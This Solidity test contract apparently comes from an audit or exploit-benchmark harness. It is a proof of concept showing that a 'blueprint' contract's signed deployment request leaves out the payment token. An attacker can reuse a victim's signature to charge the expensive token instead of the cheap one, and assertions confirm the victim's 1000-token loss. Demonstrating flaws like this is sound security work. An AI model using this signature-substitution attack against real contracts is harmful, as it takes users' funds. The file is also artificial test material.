// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_225_L01_r2 is ExhibitHarness {
    MockERC20 private highToken;
    MockERC20 private lowToken;
    address private victim;
    address private attacker;
    uint256 private constant PK = 0xA11CE;

    function _setupPaymentTokens() private {
        highToken = new MockERC20();
        lowToken = new MockERC20();

        blueprint.addPaymentAddress(address(lowToken));
        blueprint.addPaymentAddress(address(highToken));
        blueprint.setCreateAgentTokenCost(address(lowToken), 100e18);
        blueprint.setCreateAgentTokenCost(address(highToken), 1000e18);

        highToken.mint(victim, 1000e18);
        lowToken.mint(victim, 100e18);

        vm.startPrank(victim);
        highToken.approve(address(blueprint), type(uint256).max);
        lowToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();
    }

    function _register() private {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _protocol(blueprint.feeCollectionWalletAddress());
        _measureToken(address(highToken));
        _measureToken(address(lowToken));
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("victim_loss_amount", 1000e18);
        _impact("cond_victim_signature", 1);
        _impact("cond_victim_extra_approval", 1);
        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);

        victim = vm.addr(PK);
        attacker = address(0xB0B);

        _setupPaymentTokens();
        _register();

        bytes32 pid = keccak256("exploit-project");
        string memory prop = "base64Proposal";
        string memory url = "app.crestal.network";

        // Victim signs a deployment request intending the cheap token (100e18).
        // The signature omits tokenAddress, so the attacker can substitute the
        // expensive whitelisted token (1000e18) and the same signature still verifies.
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 victimHighBefore = highToken.balanceOf(victim);
        uint256 victimLowBefore = lowToken.balanceOf(victim);
        uint256 feeWalletBefore = highToken.balanceOf(blueprint.feeCollectionWalletAddress());

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(pid, prop, address(0), url, address(highToken), sig);

        // Harm: victim was charged the substituted high cost, not the intended low cost.
        assertEq(
            victimHighBefore - highToken.balanceOf(victim),
            1000e18,
            "victim did not pay the substituted high cost"
        );
        assertEq(
            highToken.balanceOf(blueprint.feeCollectionWalletAddress()) - feeWalletBefore,
            1000e18,
            "fee wallet did not receive substituted cost"
        );
        // Victim's intended cheap token was never touched.
        assertEq(lowToken.balanceOf(victim), victimLowBefore, "low token unexpectedly moved");
    }
}
